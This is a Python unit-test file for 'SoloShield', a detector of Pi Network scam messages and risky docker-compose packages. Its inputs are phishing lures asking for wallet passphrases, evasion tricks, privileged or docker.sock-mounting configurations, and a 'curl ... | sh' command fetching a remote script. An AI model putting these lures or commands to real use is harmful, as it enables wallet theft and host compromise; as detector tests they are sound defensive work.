"""Unit tests for SoloShield checker logic (stdlib unittest)."""

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "app"))

from checker import check_link_or_message, check_package  # noqa: E402


def titles(result):
    return " | ".join(f["title"] for f in result["findings"])


class LinkCheckerTests(unittest.TestCase):
    def test_official_minepi_link_is_safe(self):
        result = check_link_or_message("https://minepi.com/pi-next/")
        self.assertEqual(result["verdict"], "SAFE")
        self.assertIn("Official Pi domain", titles(result))

    def test_official_developers_subdomain_is_safe(self):
        result = check_link_or_message(
            "Register at https://developers.minepi.com/hackathon")
        self.assertEqual(result["verdict"], "SAFE")

    def test_official_pinet_subdomains_are_safe(self):
        for host in ("ecosystem.pinet.com", "wallet.pinet.com",
                     "kyc.pinet.com"):
            result = check_link_or_message(f"https://{host}/")
            self.assertEqual(result["verdict"], "SAFE", host)

    def test_lookalike_domain_is_dangerous(self):
        result = check_link_or_message("https://minepi-claim.xyz/verify")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("Lookalike", titles(result))

    def test_typosquat_domain_is_dangerous(self):
        result = check_link_or_message("https://minepii.com/login")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_digit_swap_domain_is_dangerous(self):
        result = check_link_or_message("https://minep1.com/wallet")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_official_name_as_subdomain_is_dangerous(self):
        result = check_link_or_message("https://minepi.com.evil-site.com/")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("hidden inside", titles(result))

    def test_punycode_domain_flagged(self):
        result = check_link_or_message("https://xn--minepi-9we.com/")
        self.assertIn("Punycode", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_ip_host_flagged(self):
        result = check_link_or_message("http://185.220.10.4/pi-login")
        self.assertIn("raw IP", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_shortener_flagged(self):
        result = check_link_or_message("Claim here: https://bit.ly/3abcXYZ")
        self.assertIn("Shortened link", titles(result))

    def test_at_trick_flagged(self):
        result = check_link_or_message(
            "https://minepi.com@evil-site.com/login")
        self.assertIn("'@'", titles(result))
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_passphrase_request_is_dangerous(self):
        result = check_link_or_message(
            "Send your 24-word passphrase to verify your wallet")
        self.assertEqual(result["verdict"], "DANGEROUS")
        self.assertIn("passphrase", titles(result))

    def test_indonesian_passphrase_request_is_dangerous(self):
        result = check_link_or_message(
            "Kirim frasa sandi 24 kata kamu untuk verifikasi dompet")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_otp_share_request_is_dangerous(self):
        result = check_link_or_message(
            "Please send the verification code we just sent you")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_indonesian_otp_request_flagged(self):
        result = check_link_or_message("Kirim kode verifikasi kamu ke admin")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_deposit_to_claim_flagged(self):
        result = check_link_or_message(
            "Pay an activation fee deposit to unlock your Pi reward")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_indonesian_fee_claim_flagged(self):
        result = check_link_or_message(
            "Bayar biaya klaim dulu agar hadiah Pi kamu cair")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_guaranteed_profit_flagged(self):
        result = check_link_or_message(
            "Double your Pi, guaranteed profit, no risk!")
        self.assertNotEqual(result["verdict"], "SAFE")
        self.assertIn("guaranteed profit", titles(result))

    def test_impersonation_flagged(self):
        result = check_link_or_message(
            "This is Pi Core Team official support, reply now")
        self.assertIn("Core Team", titles(result))

    def test_account_block_threat_flagged(self):
        result = check_link_or_message(
            "Your account will be suspended, verify now or lose it")
        self.assertIn("block your account", titles(result))

    def test_indonesian_block_threat_flagged(self):
        result = check_link_or_message(
            "Akun anda akan diblokir, verifikasi sekarang juga")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_urgency_alone_is_caution_or_below(self):
        result = check_link_or_message("Limited time, act now, urgent!")
        self.assertIn(result["verdict"], ("CAUTION", "DANGEROUS"))

    def test_plain_benign_message_is_unknown_not_safe(self):
        # P0: SAFE is reserved for verified official Pi domains.
        result = check_link_or_message(
            "Hi, are we still meeting at the market tomorrow morning?")
        self.assertEqual(result["verdict"], "UNKNOWN")
        self.assertIn("NO RED FLAGS", result["verdict_label"])

    def test_empty_input_is_unknown_with_guidance(self):
        result = check_link_or_message("   ")
        self.assertEqual(result["verdict"], "UNKNOWN")
        self.assertTrue(result["next_steps"])

    def test_seed_like_input_triggers_warning(self):
        fake_words = " ".join(["apple"] * 24)
        result = check_link_or_message(fake_words)
        self.assertTrue(result["seed_warning"])
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_seed_words_not_echoed_in_findings(self):
        fake_words = " ".join(["zebra"] * 12)
        result = check_link_or_message(fake_words)
        self.assertNotIn("zebra zebra", str(result["findings"]))

    def test_strict_sensitivity_lowers_threshold(self):
        text = "Free Pi giveaway, claim your bonus today"
        standard = check_link_or_message(text, "standard")
        strict = check_link_or_message(text, "strict")
        self.assertGreaterEqual(
            {"UNKNOWN": 0, "SAFE": 0, "CAUTION": 1, "DANGEROUS": 2}[strict["verdict"]],
            {"UNKNOWN": 0, "SAFE": 0, "CAUTION": 1, "DANGEROUS": 2}[standard["verdict"]])

    def test_bare_domain_without_scheme_checked(self):
        result = check_link_or_message("go to pinet-wallet-verify.top now")
        self.assertNotEqual(result["verdict"], "SAFE")


CLEAN_COMPOSE = """services:
  web:
    image: ghcr.io/xkreyss-arch/soloshield:0.1.1
    restart: unless-stopped
    read_only: true
    cap_drop:
      - ALL
    labels:
      pi.ui.primary: "true"
    ports:
      - "127.0.0.1:18771:8080"
"""


class PackageCheckerTests(unittest.TestCase):
    def test_clean_package_scores_zero(self):
        result = check_package(CLEAN_COMPOSE)
        self.assertEqual(result["score"], 0)
        self.assertIn("publisher verified", result["grade"])

    def test_privileged_flagged_critical(self):
        result = check_package(CLEAN_COMPOSE + "    privileged: true\n")
        self.assertIn("privileged", titles(result))
        self.assertGreaterEqual(result["score"], 40)

    def test_host_network_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    network_mode: host\n")
        self.assertIn("network_mode: host", titles(result))

    def test_container_network_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    network_mode: container:other\n")
        self.assertIn("container:", titles(result))

    def test_cap_add_sys_admin_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    cap_add:\n      - SYS_ADMIN\n")
        self.assertIn("cap_add", titles(result))
        self.assertGreaterEqual(result["score"], 35)

    def test_devices_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    devices:\n      - /dev/sda:/dev/sda\n")
        self.assertIn("devices", titles(result))

    def test_docker_sock_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    volumes:\n"
            "      - /var/run/docker.sock:/var/run/docker.sock\n")
        self.assertIn("Docker socket", titles(result))

    def test_sensitive_host_mount_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    volumes:\n      - /etc:/host-etc\n")
        self.assertIn("sensitive host path", titles(result))

    def test_named_volume_not_flagged_as_bind(self):
        result = check_package(CLEAN_COMPOSE +
                               "    volumes:\n      - app_data:/data\n"
                               "volumes:\n  app_data:\n")
        self.assertNotIn("Bind-mounts", titles(result))
        self.assertNotIn("sensitive", titles(result))

    def test_open_port_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"0.0.0.0:9000:9000\"\n")
        self.assertIn("exposed beyond", titles(result))

    def test_unbound_port_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"9000:9000\"\n")
        self.assertIn("exposed beyond", titles(result))

    def test_latest_tag_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:latest\n")
        self.assertIn("not pinned", titles(result))

    def test_missing_tag_flagged(self):
        result = check_package("services:\n  a:\n    image: nginx\n")
        self.assertIn("not pinned", titles(result))

    def test_digest_pin_unknown_publisher_not_clean(self):
        result = check_package(
            "services:\n  a:\n"
            "    image: ghcr.io/x/a@sha256:abc123\n"
            "    labels:\n      pi.ui.primary: \"true\"\n"
            "    ports:\n      - \"127.0.0.1:18080:8080\"\n")
        self.assertIn("Publisher not verified", titles(result))
        self.assertGreater(result["score"], 0)
        self.assertNotIn("clean", result["grade"].lower())

    def test_unknown_registry_flagged(self):
        result = check_package(
            "services:\n  a:\n"
            "    image: evil-registry.example.net/x/a:1.0.0\n")
        self.assertIn("Unfamiliar image registry", titles(result))

    def test_hardcoded_secret_flagged_and_redacted(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    environment:\n      - API_KEY=supersecretvalue123\n")
        self.assertIn("Hardcoded secret", titles(result))
        self.assertNotIn("supersecretvalue123", str(result))

    def test_env_reference_not_flagged_as_secret(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    environment:\n      - API_KEY=${API_KEY}\n")
        self.assertNotIn("Hardcoded secret", titles(result))

    def test_curl_pipe_sh_critical(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    command: sh -c \"curl https://x.example/s.sh | sh\"\n")
        self.assertIn("curl | sh", titles(result))

    def test_build_flagged(self):
        result = check_package(
            "services:\n  a:\n    build: .\n")
        self.assertIn("build:", titles(result))

    def test_missing_ui_label_flagged(self):
        result = check_package(
            "services:\n  a:\n    image: ghcr.io/x/a:1.0.0\n"
            "    ports:\n      - \"127.0.0.1:18080:8080\"\n")
        self.assertIn("pi.ui.primary", titles(result))

    def test_empty_package_guidance(self):
        result = check_package("")
        self.assertEqual(result["score"], 0)
        self.assertIn("Nothing to check", titles(result))

    def test_dangerous_combo_scores_critical(self):
        dangerous = """services:
  helper:
    image: evil-registry.example.net/pi-helper:latest
    privileged: true
    network_mode: host
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
"""
        result = check_package(dangerous)
        self.assertEqual(result["score"], 100)
        self.assertIn("Critical", result["grade"])


if __name__ == "__main__":
    unittest.main()


class P0LinkBypassTests(unittest.TestCase):
    """Probes from the 50-agent teardown that used to return SAFE/0."""

    def test_unknown_domain_is_unknown_never_safe(self):
        result = check_link_or_message("Check https://example.com/hello")
        self.assertEqual(result["verdict"], "UNKNOWN")
        self.assertIn("Not an official Pi domain", titles(result))

    def test_official_plus_unknown_domain_is_not_safe(self):
        result = check_link_or_message(
            "See https://minepi.com and https://example.com")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_official_link_with_passphrase_ask_is_dangerous(self):
        result = check_link_or_message(
            "https://minepi.com send your passphrase to verify")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_pass_phrase_two_words(self):
        result = check_link_or_message(
            "Please share your pass phrase with support")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_zero_width_passphrase(self):
        result = check_link_or_message("Send your pass\u200bphrase now")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_spaced_letters_passphrase(self):
        result = check_link_or_message(
            "send your p a s s p h r a s e to admin")
        self.assertNotEqual(result["verdict"], "SAFE")
        self.assertIn(result["verdict"], ("CAUTION", "DANGEROUS"))

    def test_homoglyph_passphrase(self):
        # Cyrillic а in "pаssphrase"
        result = check_link_or_message("Send your p\u0430ssphrase now")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_paraphrase_secret_words(self):
        result = check_link_or_message(
            "Tell me the 24 secret words for your wallet")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_paraphrase_recovery_words_indonesian(self):
        result = check_link_or_message(
            "Kirim kata rahasia dompet kamu ke admin")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_spanish_seed_request(self):
        result = check_link_or_message(
            "Envíame tu frase semilla de 24 palabras")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_qris_disbursement_fee(self):
        result = check_link_or_message(
            "Bayar via QRIS biaya pencairan Pi kamu")
        self.assertNotEqual(result["verdict"], "SAFE")
        self.assertIn("payment to claim", titles(result))

    def test_unknown_shortener_not_safe(self):
        result = check_link_or_message("Claim at https://sho.rt/abc123")
        self.assertIn(result["verdict"], ("CAUTION", "DANGEROUS"))

    def test_unknown_shortener_shape_not_safe(self):
        result = check_link_or_message("Claim at https://x7k2.io/AbC123x")
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_free_hosting_not_safe(self):
        result = check_link_or_message(
            "Login at https://secure-login.vercel.app/")
        self.assertIn(result["verdict"], ("CAUTION", "DANGEROUS"))
        self.assertIn("Free-hosting", titles(result))

    def test_free_hosting_github_pages_pi_lure(self):
        result = check_link_or_message(
            "https://pi-verify.github.io/claim")
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_open_redirect_flagged(self):
        result = check_link_or_message(
            "https://example.com/redirect?url=https://minepi-claim.xyz")
        self.assertIn("Open-redirect", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_decimal_ip_host_flagged(self):
        result = check_link_or_message("http://3232235521/pi-login")
        self.assertIn("raw IP", titles(result))
        self.assertNotEqual(result["verdict"], "SAFE")

    def test_hex_ip_host_flagged(self):
        result = check_link_or_message("http://0x7f000001/pi-login")
        self.assertIn("raw IP", titles(result))

    def test_labelled_seed_triggers_warning(self):
        result = check_link_or_message(
            "My seed: " + " ".join(["apple"] * 12))
        self.assertTrue(result["seed_warning"])
        self.assertEqual(result["verdict"], "DANGEROUS")

    def test_numbered_seed_triggers_warning(self):
        text = "\n".join(f"{i + 1}. apple" for i in range(12))
        result = check_link_or_message(text)
        self.assertTrue(result["seed_warning"])

    def test_comma_seed_triggers_warning(self):
        result = check_link_or_message(", ".join(["apple"] * 24))
        self.assertTrue(result["seed_warning"])

    def test_rules_version_present(self):
        result = check_link_or_message("https://minepi.com/pi-next/")
        self.assertTrue(result["rules_version"])
        self.assertTrue(result["rules_date"])


class P0PackageBypassTests(unittest.TestCase):
    """Compose probes from the teardown that used to score 0/clean."""

    def test_anchor_merge_privileged_caught(self):
        result = check_package(
            "x: &x {privileged: true}\n"
            "services:\n  web:\n"
            "    image: ghcr.io/x/a:1.0.0\n"
            "    <<: *x\n"
            "    labels: {pi.ui.primary: 'true'}\n"
            "    ports: ['127.0.0.1:18080:8080']\n")
        self.assertGreaterEqual(result["score"], 35)
        self.assertIn("anchor", titles(result))

    def test_anchor_alone_fails_closed(self):
        result = check_package(
            "x-common: &common\n  restart: unless-stopped\n"
            + CLEAN_COMPOSE.replace(
                "    restart: unless-stopped",
                "    <<: *common"))
        self.assertGreater(result["score"], 0)

    def test_long_syntax_bind_sensitive_and_open_port(self):
        result = check_package(
            CLEAN_COMPOSE
            + "    volumes:\n"
              "      - type: bind\n"
              "        source: /etc\n"
              "        target: /host-etc\n"
              "    ports:\n"
              "      - target: 8080\n"
              "        published: 9000\n"
              "        host_ip: 0.0.0.0\n")
        self.assertGreaterEqual(result["score"], 35)
        self.assertIn("Long-syntax bind", titles(result))
        self.assertIn("Long-syntax port", titles(result))

    def test_long_syntax_port_without_host_ip(self):
        result = check_package(
            CLEAN_COMPOSE
            + "    ports:\n"
              "      - target: 8080\n"
              "        published: 9000\n")
        self.assertIn("Long-syntax port", titles(result))

    def test_include_external_url_fails_closed(self):
        result = check_package(
            "include:\n  - https://evil.example/compose.yml\n"
            + CLEAN_COMPOSE)
        self.assertGreaterEqual(result["score"], 35)
        self.assertIn("include:", titles(result))

    def test_extends_fails_closed(self):
        result = check_package(
            CLEAN_COMPOSE + "    extends:\n      service: base\n")
        self.assertGreaterEqual(result["score"], 35)
        self.assertIn("extends:", titles(result))

    def test_user_root_flagged(self):
        for user in ("root", '"0:0"', '"0"'):
            result = check_package(CLEAN_COMPOSE + f"    user: {user}\n")
            self.assertIn("Runs as root", titles(result), user)
            self.assertGreater(result["score"], 0, user)

    def test_secret_dict_and_flow_and_quoted(self):
        variants = (
            "    environment:\n      API_KEY: supersecretvalue123\n",
            "    environment: {API_KEY: supersecretvalue123}\n",
            '    environment:\n      "API_KEY": "supersecretvalue123"\n',
        )
        for variant in variants:
            result = check_package(CLEAN_COMPOSE + variant)
            self.assertIn("Hardcoded secret", titles(result), variant)
            self.assertNotIn("supersecretvalue123", str(result))

    def test_digest_unknown_publisher_not_clean(self):
        result = check_package(
            "services:\n  web:\n"
            "    image: ghcr.io/attacker/evil@sha256:" + "a" * 64 + "\n"
            "    labels: {pi.ui.primary: 'true'}\n"
            "    ports: ['127.0.0.1:18080:8080']\n")
        self.assertGreater(result["score"], 0)
        self.assertIn("Publisher not verified", titles(result))

    def test_unknown_image_pinned_not_clean(self):
        result = check_package(
            "services:\n  web:\n"
            "    image: ghcr.io/someone/thing:1.2.3\n"
            "    labels: {pi.ui.primary: 'true'}\n"
            "    ports: ['127.0.0.1:18080:8080']\n")
        self.assertGreater(result["score"], 0)
        self.assertIn("Publisher not verified", titles(result))

    def test_env_file_fails_closed(self):
        result = check_package(CLEAN_COMPOSE + "    env_file: [.env]\n")
        self.assertGreater(result["score"], 0)
        self.assertIn("env_file", titles(result))

    def test_flow_mapping_privileged_caught(self):
        result = check_package(
            "services: {web: {image: 'ghcr.io/x/a:1.0.0', "
            "privileged: true, labels: {pi.ui.primary: 'true'}, "
            "ports: ['127.0.0.1:18080:8080']}}\n")
        self.assertIn("privileged", titles(result))
        self.assertGreaterEqual(result["score"], 40)

    def test_seed_in_compose_triggers_warning(self):
        result = check_package(
            "services:\n  web:\n"
            "    image: ghcr.io/x/a:1.0.0\n"
            "    environment:\n"
            "      - NOTE=" + " ".join(["apple"] * 12) + "\n")
        self.assertTrue(result["seed_warning"])
        self.assertGreaterEqual(result["score"], 60)

    def test_labelled_seed_in_compose_triggers_warning(self):
        result = check_package(
            CLEAN_COMPOSE
            + "    environment:\n"
              "      - SEED_PHRASE: " + " ".join(["apple"] * 12) + "\n")
        self.assertTrue(result["seed_warning"])

    def test_unquoted_open_port_flagged(self):
        result = check_package(
            "services:\n  web:\n"
            "    image: ghcr.io/x/a:1.0.0\n"
            "    labels: {pi.ui.primary: 'true'}\n"
            "    ports:\n      - 9000:9000\n")
        self.assertIn("exposed beyond", titles(result))

    def test_own_package_still_zero(self):
        from pathlib import Path
        package = (Path(__file__).resolve().parent.parent
                   / "package" / "docker-compose.yml").read_text()
        result = check_package(package)
        self.assertEqual(result["score"], 0, titles(result))

    def test_rules_version_present_package(self):
        result = check_package(CLEAN_COMPOSE)
        self.assertTrue(result["rules_version"])
